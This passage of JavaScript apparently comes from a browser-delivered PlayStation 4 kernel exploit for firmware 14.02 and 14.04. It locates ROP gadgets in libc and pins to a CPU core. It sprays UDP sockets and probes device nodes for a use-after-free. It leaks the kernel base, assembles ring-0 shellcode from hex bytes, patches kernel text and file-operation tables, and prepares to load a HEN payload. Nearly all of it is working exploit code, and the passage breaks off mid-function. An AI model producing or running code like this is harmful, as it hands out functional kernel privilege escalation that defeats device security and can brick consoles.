  if (rv !== 0 || !need) { r.note = "vmmap sizing rv=" + rv; return r; }
  const buf = alloc(need + 0x8000);
  len.dv.setUint32(0, need + 0x8000, true); len.dv.setUint32(4, 0, true);
  rv = sc(S.sysctl, mib.at, 4, buf.at, len.at, 0, 0).i32;
  const used = Math.min(len.dv.getUint32(0, true), buf.u8.length);
  if (rv !== 0 || !used) { r.note = "vmmap read rv=" + rv; return r; }

  const span = HOST.last;
  const cand = [];
  let off = 0;
  while (off + 8 <= used) {
    const size = buf.dv.getInt32(off, true);
    if (size <= 0 || off + size > used) break;
    r.entries++;
    const start = qAt(buf, off + 8), stop = qAt(buf, off + 16);
    MAPS.push([start, stop]);
    if (r.first.length < 4) r.first.push(text(start) + "-" + text(stop));
    const bytes = (stop.hi - start.hi) * LOW + (stop.low - start.low);
    if (start.hi > 0 && (start.low & 0x3fff) === 0 && bytes >= span) {
      cand.push(start); r.big++;
    }
    off += size;
  }

  const probes = [GADGETS.pivot, GADGETS.memcpy];
  for (let i = 0; i < cand.length; i++) {
    let all = true;
    for (let k = 0; k < probes.length && all; k++) {
      const want = unhex(probes[k][1]);
      if (!sameBytes(rdbuf(plus(cand[i], probes[k][0]), want.length), want)) all = false;
    }
    if (all) { r.base = cand[i]; return r; }
  }
  r.note = "no mapping carries the gadget shape (" + r.big + " of " + r.entries + " long enough)";
  return r;
}

function findLib(name) {
  const r = { base: null, rv: null, count: 0, seen: [], note: null };
  const list = alloc(4 * 0x300), count = alloc(8);
  count.dv.setUint32(0, 0, true); count.dv.setUint32(4, 0, true);
  r.rv = sc(S.dynlib_get_list, list.at, 0x300, count.at).i32;
  r.count = count.dv.getUint32(0, true);
  if (r.rv !== 0) { r.note = "dynlib_get_list rv=" + r.rv; return r; }
  if (!r.count) { r.note = "the module list came back empty"; return r; }

  const info = alloc(0x160);
  for (let i = 0; i < r.count; i++) {
    info.u8.fill(0);
    info.dv.setUint32(0, 0x160, true);
    const rv = sc(S.dynlib_get_info, list.dv.getUint32(i * 4, true), info.at).i32;
    if (rv !== 0) continue;
    let nm = "";
    for (let k = 8; k < 0x100 && info.u8[k] !== 0; k++) nm += String.fromCharCode(info.u8[k]);
    if (r.seen.length < 6) r.seen.push(nm);
    if (nm === name) {
      let b = qAt(info, 0x108);
      if (!isZero(b)) { r.base = b; r.at = "0x108"; return r; }
      const cand = [];
      for (let o = 8; o + 8 <= 0x160; o += 8) {
        const q = qAt(info, o);
        if (isZero(q)) continue;
        if (q.hi > 0x40) continue;
        if ((q.low & 0x3fff) !== 0) continue;
        cand.push("+0x" + o.toString(16) + "=" + text(q));
        if (r.base === null) { r.base = q; r.at = "+0x" + o.toString(16); }
      }
      r.note = cand.length
        ? ("base not at +0x108; grid aligned candidates: " + cand.join(" "))
        : "found " + name + " but no plausible base anywhere in the info struct";
      return r;
    }
  }
  r.note = name + " is not among the " + r.count + " modules";
  return r;
}

function pinCore() {
  const mask = alloc(16);
  mask.u8.fill(0);
  let rv = sc(S.cpuset_getaffinity, 3, 1, -1, 16, mask.at).i32;
  if (rv !== 0) return { ok: false, note: "getaffinity rv=" + rv };

  let core = -1, allowed = [];
  for (let b = 0; b < 128; b++) {
    if ((mask.u8[b >> 3] >> (b & 7)) & 1) { if (core < 0) core = b; allowed.push(b); }
  }
  if (core < 0) return { ok: false, note: "no core in the mask" };

  mask.u8.fill(0);
  mask.u8[core >> 3] = 1 << (core & 7);
  rv = sc(S.cpuset_setaffinity, 3, 1, -1, 16, mask.at).i32;
  return { ok: rv === 0, core: core, allowed: allowed.join(","), note: "setaffinity rv=" + rv };
}

const PADDING = 0x0b3a300;
const OFF_STUB = 0x100, OFF_DEVS = 0x110, OFF_QUEUES = 0x170;
const RET0 = 0x00c3c031;

function rehangRing0(k, room, ofs, list, from, copy) {
  if (!list.length || list.length > 256 || !from) return null;
  for (let i = 0; i < list.length; i++) wr4(plus(room, STAGE + i * 4), list[i]);
  const c = k.begin();
  c.hex("31c0");
  c.hex("48be").qw(plus(room, STAGE));
  c.hex("48b9").qw(splitNum(list.length));
  c.hex("49b8").qw(ofs);
  c.hex("49b9").qw(from);
  c.hex("49ba").qw(copy);
  c.hex("4885c9").hex("7421").hex("486316").hex("4883c604").hex("48ffc9");
  c.hex("4d8b1cd0").hex("4d85db").hex("74e8").hex("4d394b08").hex("75e2");
  c.hex("4d895308").hex("ffc0").hex("ebda");
  c.hex("48ba").qw(plus(room, OUT)).hex("488902");
  if (!k.run()) return null;
  return rd4(plus(room, OUT));
}

function countOffRing0(k, room, ofs, list, copy) {
  if (!list.length || list.length > 256) return null;
  for (let i = 0; i < list.length; i++) wr4(plus(room, STAGE + i * 4), list[i]);
  const c = k.begin();
  c.hex("31c0");
  c.hex("48be").qw(plus(room, STAGE));
  c.hex("48b9").qw(splitNum(list.length));
  c.hex("49b8").qw(ofs);
  c.hex("49ba").qw(copy);
  c.hex("4885c9").hex("741d").hex("486316").hex("4883c604").hex("48ffc9");
  c.hex("4d8b1cd0").hex("4d85db").hex("7406").hex("4d395308").hex("74e2");
  c.hex("ffc0").hex("ebde");
  c.hex("48ba").qw(plus(room, OUT)).hex("488902");
  if (!k.run()) return null;
  return rd4(plus(room, OUT));
}

function teardown(k, kbase, ofs, devs, queues, room) {
  const kat = function (rva) { return plus(kbase, rva); };
  const fileOf = function (fd) { return k.read_v(plus(ofs, fd * 8)); };

  const stub = kat(PADDING + OFF_STUB);
  const dtab = kat(PADDING + OFF_DEVS);
  const qtab = kat(PADDING + OFF_QUEUES);

  say("[t] reading the padding at " + text(stub));
  const there = k.read_v(stub);
  if (!there) { say("[t] kernel text not readable at " + text(stub)); return false; }
  say("[t] it holds " + text(there));
  if ((there.low >>> 0) === (RET0 >>> 0)) {
    say("[t] the stub is already there from an earlier run");
  } else if (isZero(there)) {
    if (!k.write_v(stub, v(RET0, 0))) { say("[t] kernel text not writable"); return false; }
    const back = k.read_v(stub);
    if (!back || (back.low >>> 0) !== (RET0 >>> 0)) { say("[t] the stub did not stick"); return false; }
  } else {
    say("[t] something else is at " + text(stub) + ": " + text(there)); return false;
  }

  const clone = function (from, to, what) {
    for (let i = 0; i <= 10; i++) {
      let q = k.read_v(plus(from, i * 8));
      if (!q) { say("[t] " + what + " unreadable at +0x" + (i * 8).toString(16)); return false; }
      if (i === 7) q = stub;
      if (!k.write_v(plus(to, i * 8), q)) { say("[t] " + what + " not writable"); return false; }
    }
    const c = k.read_v(plus(to, 0x38));
    return c !== null && same(c, stub);
  };

  const original = function (list, copy) {
    for (let i = 0; i < list.length; i++) {
      const f = fileOf(list[i]);
      if (f && inHeap(f)) {
        const cur = k.read_v(plus(f, 0x08));
        if (cur && inText(cur) && !same(cur, copy)) return cur;
      }
    }
    return null;
  };
  const ready = function (copy) {
    const c = k.read_v(plus(copy, 0x38));
    return c !== null && same(c, stub);
  };
  const rehang = function (list, from, copy) {
    let moved = 0;
    for (let i = 0; i < list.length; i++) {
      const f = fileOf(list[i]);
      const cur = (f && inHeap(f)) ? k.read_v(plus(f, 0x08)) : null;
      if (cur && same(cur, copy)) moved++;
      else if (cur && from && same(cur, from) && k.write_v(plus(f, 0x08), copy)) moved++;
    }
    return moved;
  };

  say("[t] looking for the device table across " + devs.length + " handles");
  const devOps = original(devs, dtab);
  if (devOps) {
    if (!ready(dtab) && !clone(devOps, dtab, "device table")) return false;
  } else if (!ready(dtab)) {
    say("[t] no device table to copy -- nothing done"); return false;
  }
  let moved = rehangRing0(k, room, ofs, devs, devOps, dtab);
  if (moved === null) { say("[t] rehanging one at a time"); moved = rehang(devs, devOps, dtab); }
  say("[t] " + moved + " of " + devs.length + " handles on the copy");

  let movedq = 0;
  if (queues && queues.length) {
    const qOps = original(queues, qtab);
    if (qOps && !same(qOps, devOps || qtab)) {
      if (ready(qtab) || clone(qOps, qtab, "queue table")) movedq = rehang(queues, qOps, qtab);
    } else if (ready(qtab)) movedq = queues.length;
  }
  say("[t] " + movedq + " of " + (queues ? queues.length : 0) + " queues on the copy");

  let notes = 0;
  for (let i = 0; queues && i < queues.length; i++) {
    const f = fileOf(queues[i]);
    if (!f || !inHeap(f)) continue;
    const kq = k.read_v(f);
    if (!kq || !inHeap(kq)) continue;
    const w = k.read_v(plus(kq, 0xa0));
    if (!w) continue;
    if ((w.hi >>> 0) !== 0) { if (k.write_v(plus(kq, 0xa0), v(w.low, 0))) notes++; }
    else notes++;
  }
  say("[t] note lists emptied on " + notes + " of " + (queues ? queues.length : 0) + " queues");

  let left = countOffRing0(k, room, ofs, devs, dtab);
  if (left === null) {
    left = 0;
    for (let i = 0; i < devs.length; i++) {
      const f = fileOf(devs[i]);
      const cur = (f && inHeap(f)) ? k.read_v(plus(f, 0x08)) : null;
      if (!(cur && same(cur, dtab))) left++;
    }
  }
  if (left === 0 && moved > 0) { say("[t] all " + devs.length + " handles are on the copy"); return true; }
  say("[t] " + left + " handles are still on the original -- the page must not go away");
  return false;
}

export function probeAfterglow(ctx) {
  STATE.ctx = ctx;
  const out = { ok: false, reasons: [] };
  const no = function (why) { out.reasons.push(why); };

  const noStub = seedStubs();
  out.stubs = noStub.length ? ("missing " + noStub.join(",")) : "all resolved";
  if (noStub.length) no("no libkernel stub for syscall " + noStub.join(","));

  let lib = findLib("libSceLibcInternal.sprx");
  if (!lib.base) {
    const m = findLibByShape();
    if (m.base) { lib = { base: m.base, at: "gadget shape", count: lib.count, seen: lib.seen }; }
    else say("AG libc: " + m.note + " | entries=" + m.entries
             + " first=[" + m.first.join(" ") + "]");
  }
  const libc = lib.base;
  out.libc = libc ? (text(libc) + " via " + lib.at) : "not found";
  out.modules = lib.count;
  if (!libc) {
    no(lib.note || "libSceLibcInternal is not mapped");
    say("probe: stubs=" + out.stubs + " modules=" + lib.count + " rv=" + lib.rv
        + " seen=[" + lib.seen.join(" ") + "] -- " + out.reasons.join("; "));
    return out;
  }

  let missing = null;
  for (const name in GADGETS) {
    const want = unhex(GADGETS[name][1]);
    if (!sameBytes(rdbuf(plus(libc, GADGETS[name][0]), want.length), want)) { missing = name; break; }
  }
  out.gadgets = missing ? ("missing " + missing) : "all present";
  if (missing) no("gadget " + missing + " is missing -- different libc build");

  let dirty = 0;
  for (let off = 0; off <= HOST.last - HOST.free - 4; off += 4) {
    if (rd4(plus(libc, HOST.free + off)) !== 0) dirty++;
  }
  out.tail = (HOST.last - HOST.free) + " bytes, " + dirty + " dwords non zero";
  if (dirty) no("the spare room behind libc is occupied");

  let node = null;
  for (let i = 0; i < PROBE_NODES.length; i++) {
    const fd = sc(S.open, cstr(PROBE_NODES[i]).at, 0).i32;
    if (fd >= 0) { node = PROBE_NODES[i]; break; }
  }
  out.probeNode = node;
  if (!node) no("no usable device node for the probe descriptor");

  const held = [];
  if (!_is1404) {
    // 14.02: gate on dipsw clone-hold (take() used APM path)
    for (let i = 0; i < 20; i++) {
      const fd = sc(S.open, cstr("/dev/dipsw").at, 0).i32;
      if (fd < 0) break;
      held.push(fd);
    }
    out.apm = held.length ? (held.length + " clones held") : ("refused, errno " + host().errno());
    if (!held.length) no("/dev/dipsw cannot be opened in this sandbox");
  } else {
    // 14.04: take() uses pipe+dup UAF — dipsw not needed
    out.apm = "skipped (14.04 pipe-based path)";
    say("[probe] 14.04: skipping dipsw clone-hold check — pipe+dup UAF path");
  }

  // dipsw has no numbered unit nodes; verify we can open the base path 3+ times.
  let multiOpen = 0;
  const multiTemps = [];
  if (!_is1404) {
    for (let u = 0; u < 4; u++) {
      const fd = sc(S.open, cstr("/dev/dipsw").at, 0).i32;
      if (fd >= 0) { multiOpen++; multiTemps.push(fd); }
      else break;
    }
    for (let i = 0; i < multiTemps.length; i++) sc(S.close, multiTemps[i]);
  } else {
    multiOpen = 4; // pipe-based path doesn't need dipsw multi-open
  }
  out.units = multiOpen;
  out.unitList = multiOpen >= 3 ? ("base-path x" + multiOpen) : ("only " + multiOpen);
  out.unitRefused = multiOpen >= 3 ? "-" : ("multi-open failed at " + multiOpen);
  if (multiOpen < 3) no("only " + multiOpen + " simultaneous dipsw opens (need 3+)");

  const pin = pinCore();
  out.pin = pin.ok ? ("core " + pin.core + " of [" + pin.allowed + "]") : ("FAILED: " + pin.note);
  if (!pin.ok) no("cannot pin to a cpu: " + pin.note);

  const socks = [];
  for (let i = 0; i < TUNE.sprays; i++) {
    const fd = sc(S.socket, 2, 2, 0).i32;
    if (fd < 0) break;
    socks.push(fd);
  }
  out.udp = socks.length;

  if (socks.length) {
    const body = alloc(TUNE.object); body.u8.fill(0);
    const req = alloc(40);
    req.dv.setUint32(0, 1, true);
    pokeAt(req, 8, alloc(16).at);
    req.dv.setUint32(16, 16, true);
    pokeAt(req, 24, body.at);
    req.dv.setUint32(32, TUNE.object, true);
    const stub = stubFor(S.setsockopt);
    const nb = (host().prepareMany && host().runPrepared && stub) ? (STATE.batch || TUNE.batch) : 0;
    let t0, t1;
    if (nb) {
      const calls = [];
      for (let i = 0; i < socks.length; i++) calls.push([stub, [socks[i], 17, 128, req.at, 40]]);
      const fertig = [];
      for (let i = 0; i < calls.length; i += nb) {
        try { fertig.push(host().prepareMany(calls.slice(i, i + nb))); }
        catch (e) { fertig.length = 0; break; }
      }
      if (fertig.length) {
        host().runPrepared(fertig[0]);
        t0 = performance.now();
        for (let i = 0; i < fertig.length; i++) host().runPrepared(fertig[i]);
        t1 = performance.now();
        out.window = (t1 - t0).toFixed(2) + " ms in " + fertig.length + " entries";
      }
    }
    if (out.window === undefined) {
      t0 = (typeof performance !== "undefined") ? performance.now() : Date.now();
      for (let i = 0; i < socks.length; i++) sc(S.setsockopt, socks[i], 17, 128, req.at, 40);
      t1 = (typeof performance !== "undefined") ? performance.now() : Date.now();
      out.window = (t1 - t0).toFixed(1) + " ms, one entry each (no batching)";
    }
  } else out.window = "not measured";

  for (let i = 0; i < socks.length; i++) sc(S.close, socks[i]);
  if (socks.length < TUNE.sprays) {
    no("only " + socks.length + " udp sockets, " + TUNE.sprays + " is a hard floor");
  }

  out.ok = out.reasons.length === 0;
  say("probe libc   " + out.libc);
  say("probe gadget " + out.gadgets + ", tail " + out.tail);
  say("probe apm    " + out.apm + ", node " + out.probeNode);
  say("probe units  " + out.units + " open: " + out.unitList);
  say("probe refused " + out.unitRefused);
  say("probe pin    " + out.pin);
  say("probe window " + out.window);
  say("probe UDP    " + out.udp + " of " + TUNE.sprays + " needed");
  say("probe SHOTS  " + out.units + " units, a run needs 3");
  if (out.ok) say("probe VERDICT usable");
  else for (let i = 0; i < out.reasons.length; i++) say("probe BLOCKED " + out.reasons[i]);
  return out;
}

async function attempt(ctx, opts) {
  STATE.ctx = ctx;
  opts = opts || {};
  STATE.retry = false;
  const ua = navigator.userAgent || "";
  const is1402 = /PlayStation\s+4[\/ ]14\.02(?![0-9])/i.test(ua);
  const is1404 = /PlayStation\s+4[\/ ]14\.04(?![0-9])/i.test(ua);
  _is1404 = is1404; // expose to module-scope helpers (loadPayload size guard)
  if (is1404) {
    say("Akatsuki KERNEL PORT v4: FW 14.04 — K offsets + PATCHES + BOOTSTRAP from afterglow-web (VERIFIED), swap_rbp=0x0a81418");
    Object.assign(K, K_1404);
    BOOTSTRAP = BOOTSTRAP_1404;
  } else if (is1402) {
    say("Akatsuki KERNEL PORT v3: HEN184 FW 14.02; clean-kernel 15-site byte guard");
  } else {
    say("[preflight] Unsupported user agent; refusing to run exploit");
    return false;
  }
  // fw-aware preflight: try hen1404.bin on 14.04 hw, fall back to hen1402_184.bin
  const henBin = is1404 ? "hen1404.bin" : "hen1402_184.bin";
  let preflightHen = await fetchBytes(henBin, "preflight");
  if (is1404 && (!preflightHen || !preflightHen.length)) {
    say("[preflight] hen1404.bin not found, falling back to hen1402_184.bin on 14.04 hw");
    preflightHen = await fetchBytes("hen1402_184.bin", "preflight");
  }
  if (!preflightHen || !preflightHen.length) {
    say("[preflight] HEN bin missing (tried " + henBin + "); no kernel operations performed");
    return false;
  }
  if (!is1404 && preflightHen.length !== 764096) {
    say("[preflight] hen1402_184.bin wrong size " + preflightHen.length + " (expected 764096); no kernel operations performed");
    return false;
  }
  if (preflightHen[0] !== 0xE9) {
    say("[preflight] HEN bin does not start with jmp (0xE9); not a raw payload, refusing");
    return false;
  }
  say("[preflight] HEN bin OK (" + preflightHen.length + " bytes, " + henBin + ")");

  const missing = seedStubs();
  if (missing.length) {
    say("  no libkernel stub for syscall " + missing.join(",") + " -- stopping here");
    return false;
  }

  const pin = pinCore();
  if (!pin.ok) {
    say("  cpu pin failed (" + pin.note + ") -- refusing to go on.");
    say("  Unpinned, the free and the refill land in different per cpu buckets,");
    say("  the hole is filled by somebody else, and ring 0 continues on that");
    say("  stranger's stack pointer. That is a dead console, not a bad run.");
    return false;
  }
  say("  pinned to core " + pin.core + " of [" + pin.allowed + "]");

  {
    const m0 = sc(S.mmap, 0, 0x4000, 3, 0x1002, -1, 0);
    if (m0.i32 !== -1 && sc(S.mprotect, v(m0.lo, m0.hi), 0x4000, 7).i32 === 0) {
      say("  this kernel is already open -- a run has succeeded on this boot.");
      say("  Not firing again; reboot the console for a fresh one.");
      return false;
    }
  }

  let lib = findLib("libSceLibcInternal.sprx");
  if (!lib.base) lib = findLibByShape();
  const libc = lib.base;
  if (!libc) { say("  " + (lib.note || "libc is not mapped")); return false; }

  const gad = {};
  for (const name in GADGETS) {
    const want = unhex(GADGETS[name][1]);
    const at = plus(libc, GADGETS[name][0]);
    if (!sameBytes(rdbuf(at, want.length), want)) {
      say("  gadget " + name + " is missing -- this is not the libc build we know");
      return false;
    }
    gad[name] = at;
  }

  // --- APM pre-flight probe ---
  {
    const cloneFd0 = sc(S.open, cstr("/dev/dipsw").at, 0).i32;
    const cloneFd1 = cloneFd0 < 0 ? sc(S.open, cstr("/dev/dipsw").at, 2).i32 : cloneFd0;
    const cloneOk  = cloneFd1 >= 0;
    if (cloneOk) sc(S.close, cloneFd1);
    // dipsw has no numbered unit nodes; count how many times we can open the base path
    let multiCount = 0;
    const multiTemps2 = [];
    for (let u = 0; u < 4; u++) {
      const fd = sc(S.open, cstr("/dev/dipsw").at, 0).i32;
      if (fd >= 0) { multiCount++; multiTemps2.push(fd); } else break;
    }
    for (let i = 0; i < multiTemps2.length; i++) sc(S.close, multiTemps2[i]);
    // kqueue probe: does dipsw actually support EVFILT_READ?
    let kqOk = false;
    if (cloneOk) {
      const probeFd = sc(S.open, cstr("/dev/dipsw").at, 0).i32;
      if (probeFd >= 0) {
        const probeQ = sc(S.kqueue).i32;
        if (probeQ >= 0) {
          const kev = alloc(32);
          kev.dv.setUint32(0, probeFd >>> 0, true);
          kev.dv.setUint32(4, 0, true);
          kev.dv.setUint16(8, 0xFFFF, true);       // EVFILT_READ
          kev.dv.setUint16(10, 0x0001, true);       // EV_ADD
          kev.dv.setUint32(12, 0, true);
          kev.u8.fill(0, 16, 32);
          const armRv = sc(S.kevent, probeQ, kev.at, 1, 0, 0, 0).i32;
          kqOk = (armRv === 0);
          say("[preflight] dipsw kqueue EVFILT_READ: " + (kqOk ? "ok" : "FAILED rv=" + armRv + " errno=" + host().errno()));
          sc(S.close, probeQ);
        }
        sc(S.close, probeFd);
      }
    }
    // when dipsw kqueue works, use it as the device (14.02 path)
    if (kqOk && !_kqDevice) {
      _kqDevice = "/dev/dipsw";
      say("[preflight] dipsw kqfilter works — selecting as UAF device");
    }

    // if dipsw doesn't support kqueue, run expanded probe
    if (!kqOk) {
      say("[preflight] dipsw has no kqueue support — running expanded probe ...");

      // helper: test a fd against a kqueue filter, returns 0 on success
      const kqTest = function (fd, filt) {
        const tq = sc(S.kqueue).i32;
        if (tq < 0) return -99;
        const te = alloc(32);
        te.dv.setUint32(0, fd >>> 0, true);
        te.dv.setUint32(4, 0, true);
        te.dv.setUint16(8, filt & 0xFFFF, true);  // EVFILT
        te.dv.setUint16(10, 0x0001, true);         // EV_ADD
        te.dv.setUint32(12, 0, true);
        te.u8.fill(0, 16, 32);
        const rv = sc(S.kevent, tq, te.at, 1, 0, 0, 0).i32;
        sc(S.close, tq);
        return rv;
      };

      // --- 1. test pipe ---
      {
        const pbuf = alloc(8);
        const prv = sc(S.pipe, pbuf.at).i32;
        if (prv === 0) {
          const prd = pbuf.dv.getInt32(0, true);
          const pwr = pbuf.dv.getInt32(4, true);
          const rdRv = kqTest(prd, 0xFFFF);   // EVFILT_READ
          const wrRv = kqTest(pwr, 0xFFFE);   // EVFILT_WRITE
          say("[kq-probe] pipe read-end kqueue READ=" + (rdRv === 0 ? "OK" : "FAIL rv=" + rdRv)
              + "  write-end WRITE=" + (wrRv === 0 ? "OK" : "FAIL rv=" + wrRv));
          sc(S.close, prd); sc(S.close, pwr);
        } else {
          say("[kq-probe] pipe() FAILED rv=" + prv + " errno=" + host().errno());
        }
      }

      // --- 2. test socket ---
      {
        const sfd = sc(S.socket, 2, 2, 0).i32;  // AF_INET, SOCK_DGRAM
        if (sfd >= 0) {
          const srdRv = kqTest(sfd, 0xFFFF);
          const swrRv = kqTest(sfd, 0xFFFE);
          say("[kq-probe] socket(UDP) READ=" + (srdRv === 0 ? "OK" : "FAIL rv=" + srdRv)
              + "  WRITE=" + (swrRv === 0 ? "OK" : "FAIL rv=" + swrRv));
          sc(S.close, sfd);
        }
        const tfd = sc(S.socket, 2, 1, 0).i32;  // AF_INET, SOCK_STREAM
        if (tfd >= 0) {
          const trdRv = kqTest(tfd, 0xFFFF);
          const twrRv = kqTest(tfd, 0xFFFE);
          say("[kq-probe] socket(TCP) READ=" + (trdRv === 0 ? "OK" : "FAIL rv=" + trdRv)
              + "  WRITE=" + (twrRv === 0 ? "OK" : "FAIL rv=" + twrRv));
          sc(S.close, tfd);
        }
      }

      // --- 3. test socketpair ---
      {
        const spbuf = alloc(8);
        const sprv = sc(S.socketpair, 1, 1, 0, spbuf.at).i32;  // AF_UNIX, SOCK_STREAM
        if (sprv === 0) {
          const sp0 = spbuf.dv.getInt32(0, true);
          const sp1 = spbuf.dv.getInt32(4, true);
          const sp0r = kqTest(sp0, 0xFFFF);
          const sp0w = kqTest(sp0, 0xFFFE);
          say("[kq-probe] socketpair(UNIX) fd0 READ=" + (sp0r === 0 ? "OK" : "FAIL")
              + " WRITE=" + (sp0w === 0 ? "OK" : "FAIL"));
          sc(S.close, sp0); sc(S.close, sp1);
        } else {
          say("[kq-probe] socketpair() FAILED rv=" + sprv + " errno=" + host().errno());
        }
      }

      // --- 4. expanded device scan with both EVFILT_READ and EVFILT_WRITE ---
      const kqCandidates = [
        // 14.04 cdevsw scan: renamed dipsw successor — top priority
        "/dev/dipsw_dev",
        // original candidates
        "/dev/apm", "/dev/notification0", "/dev/notification1",
        "/dev/random", "/dev/urandom", "/dev/null", "/dev/zero", "/dev/rng",
        "/dev/crypto", "/dev/dce", "/dev/hdmi", "/dev/camera",
        "/dev/dmem0", "/dev/dmem1", "/dev/dmem2", "/dev/gc",
        "/dev/ajm", "/dev/av_control", "/dev/icc_power", "/dev/icc_configuration",
        "/dev/sbl_srv", "/dev/mbus_kmod", "/dev/console", "/dev/tty",
        "/dev/ptmx", "/dev/bpf", "/dev/bpf0",
        "/dev/hmd_cmd", "/dev/hmd_snsr", "/dev/uart_icc",
        "/dev/nvhost-ctrl", "/dev/syscon", "/dev/acpi",
        "/dev/pfskey", "/dev/srtc", "/dev/bluetooth",
        "/dev/notification_server", "/dev/aout0", "/dev/aout1",
        "/dev/mixer0", "/dev/dsp0", "/dev/cd0",
        // cdevsw audit (14.04 kernel — custom kqfilter)
        "/dev/zlib", "/dev/luke", "/dev/bt", "/dev/mbus",
        "/dev/mbus_av", "/dev/ctrlp", "/dev/auditpipe",
        "/dev/evtr", "/dev/mpath", "/dev/cayman",
        // 14.04 cdevsw scan: additional devices with kqfilter confirmed in dump
        "/dev/notification", "/dev/eventlog", "/dev/sdk_eventlog",
        "/dev/icc_thermal", "/dev/icc_indicator", "/dev/icc_fan",
        "/dev/icc_device_power", "/dev/icc_sc_config",
        "/dev/devact", "/dev/gbase", "/dev/dbggc",
        "/dev/pltauth0", "/dev/pltauth1", "/dev/driveauth",
        "/dev/npdrm", "/dev/authmgr", "/dev/vtrm",
        "/dev/idata", "/dev/dngl", "/dev/qafutkn",
        "/dev/lvp_config", "/dev/rnps", "/dev/ctrlp_sync",
        "/dev/sshot", "/dev/pfsctldev", "/dev/gsched_is", "/dev/diag",
        "/dev/uvd", "/dev/vce", "/dev/scanin", "/dev/spk",
        "/dev/lvd", "/dev/bd_sched", "/dev/hid",
        "/dev/pup_update", "/dev/s3da", "/dev/bluetooth_hid",
        "/dev/devstat",
      ];
      for (let ci = 0; ci < kqCandidates.length; ci++) {
        const cpath = kqCandidates[ci];
        const cfd = sc(S.open, cstr(cpath).at, 0).i32;
        const cfd2 = cfd < 0 ? sc(S.open, cstr(cpath).at, 2).i32 : cfd;
        if (cfd2 < 0) { say("[kq-probe] " + cpath + " open=NO e=" + host().errno()); continue; }
        const rr = kqTest(cfd2, 0xFFFF);  // EVFILT_READ
        const wr = kqTest(cfd2, 0xFFFE);  // EVFILT_WRITE
        const tag = (rr === 0 ? "RD=OK" : "RD=NO") + " " + (wr === 0 ? "WR=OK" : "WR=NO");
        if (rr === 0 || wr === 0) {
          // found one — also test multi-open
          const extras = [];
          for (let mi = 0; mi < 4; mi++) {
            const mfd = sc(S.open, cstr(cpath).at, 0).i32;
            if (mfd >= 0) extras.push(mfd); else break;
          }
          say("[kq-probe] " + cpath + " " + tag + " multi=" + (extras.length + 1) + " *** HIT ***");
          for (let mi = 0; mi < extras.length; mi++) sc(S.close, extras[mi]);
          // store first device with kqfilter + multi-open for use in take()
          if (!_kqDevice && rr === 0 && extras.length >= 1) {
            _kqDevice = cpath;
            say("[kq-probe] >>> selected " + cpath + " as UAF device (kqfilter + multi-open)");
          }
        } else {
          say("[kq-probe] " + cpath + " " + tag);
        }
        sc(S.close, cfd2);
      }
    }

    say("[preflight] dipsw clone=" + (cloneOk ? "ok" : ("REFUSED errno=" + host().errno()))
        + " rdwr=" + (cloneFd0 < 0 && cloneFd1 >= 0 ? "needed" : "not-needed")
        + " multi-open=" + multiCount + "/4"
        + " kqueue=" + (kqOk ? "ok" : "UNSUPPORTED")
        + (_kqDevice ? " alt-device=" + _kqDevice : ""));
    if (!cloneOk) {
      say("[preflight] /dev/dipsw refused -- running device probe to find alternative UAF source");
      // probe candidate clone devices: anything openable here could replace APM
      const probes = [
        "/dev/dipsw",
        "/dev/dipsw_dev",
        "/dev/crypto",
        "/dev/nvhost-ctrl",
        "/dev/gc",
        "/dev/hmd_cmd",
        "/dev/hmd_snsr",
        "/dev/icc_power",
        "/dev/icc_configuration",
        "/dev/uart_icc",
        "/dev/sbl_srv",
        "/dev/dmem0",
        "/dev/dmem1",
        "/dev/dmem2",
        "/dev/null",
        "/dev/zero",
        "/dev/random",
        "/dev/urandom",
        "/dev/console",
        "/dev/dce",
        "/dev/hdmi",
        "/dev/camera",
        "/dev/syscon",
        "/dev/acpi",
        "/dev/pfskey",
        "/dev/rng",
        "/dev/srtc",
        "/dev/notification_server",
        "/dev/bluetooth",
        // cdevsw audit (14.04 custom kqfilter)
        "/dev/zlib", "/dev/luke", "/dev/bt", "/dev/mbus",
        "/dev/mbus_av", "/dev/ctrlp", "/dev/auditpipe",
        "/dev/evtr", "/dev/mpath", "/dev/cayman",
      ];
      const ok = [], refused = [];
      for (let pi = 0; pi < probes.length; pi++) {
        const pfd = sc(S.open, cstr(probes[pi]).at, 0).i32;
        if (pfd >= 0) { ok.push(probes[pi]); sc(S.close, pfd); }
        else { refused.push(probes[pi] + ":e" + host().errno()); }
      }
      say("[devprobe] OPEN:    " + (ok.length ? ok.join("  ") : "(none)"));
      say("[devprobe] REFUSED: " + refused.slice(0, 10).join("  "));
      if (refused.length > 10) say("[devprobe] REFUSED(cont): " + refused.slice(10).join("  "));
      if (!is1404) {
        say("[preflight] /dev/dipsw refused -- cannot continue until alternative spray is wired in");
        return false;
      }
      if (_kqDevice) {
        say("[preflight] 14.04: using device " + _kqDevice + " for UAF (kqfilter confirmed)");
      } else {
        say("[preflight] 14.04: no kqfilter device found (dipsw_dev missing too) — pipe fallback (spray will likely miss)");
      }
    }
  }
  // --- end APM pre-flight ---

  const shot = shooter(gad);
  shot.libc = libc;  // needed by threaded pipe race path for codeAt(HOST.free)
  const hostPage = plus(libc, HOST.page), hostFree = plus(libc, HOST.free);

  let kbase = STATE.base;
  if (kbase) {
    say("[1] base " + text(kbase) + ", carried over from this boot");
  } else {
    const win = alloc(TUNE.window + 16);
    wipe(win, TUNE.window + 16);

    const r = shot.take(function (c) {
      c.gad("rcx"); c.num(14); c.gad("shr"); c.gad("shl");
      c.grab(win.at, TUNE.window);
    });

    const at = function (off) { return qAt(win, off); };

    let found = null;
    for (let off = 0; off <= TUNE.window - 0x20; off += 8) {
      const a = at(off);
      if (a.hi === 0xffffffff) {
        const b = at(off + 8), c2 = at(off + 0x10), d = at(off + 0x18);
        if (b.hi === 0xffffffff && c2.hi === 0xffffffff && d.hi === 0xffffffff
            && ((b.low - a.low) >>> 0) === 0x20
            && ((c2.low - a.low) >>> 0) === 0x40
            && ((d.low - a.low) >>> 0) === 0x50) { found = a; break; }
      }
    }

    let voted = null;
    {
      const mark = K.anchor % 0x4000, tally = {};
      for (let off = 0; off <= TUNE.window - 8; off += 8) {
        const a = at(off);
        if (a.hi === 0xffffffff && a.low !== 0xffffffff && a.low % 0x4000 === mark) {
          const b = (a.low - K.anchor) >>> 0;
          if (b % 0x4000 === 0) tally[b] = (tally[b] || 0) + 1;
        }
      }
      let best = null, top = 0, second = 0;
      for (const b in tally) {
        const n = tally[b];
        if (n > top) { second = top; best = Number(b); top = n; }
        else if (n > second) second = n;
      }
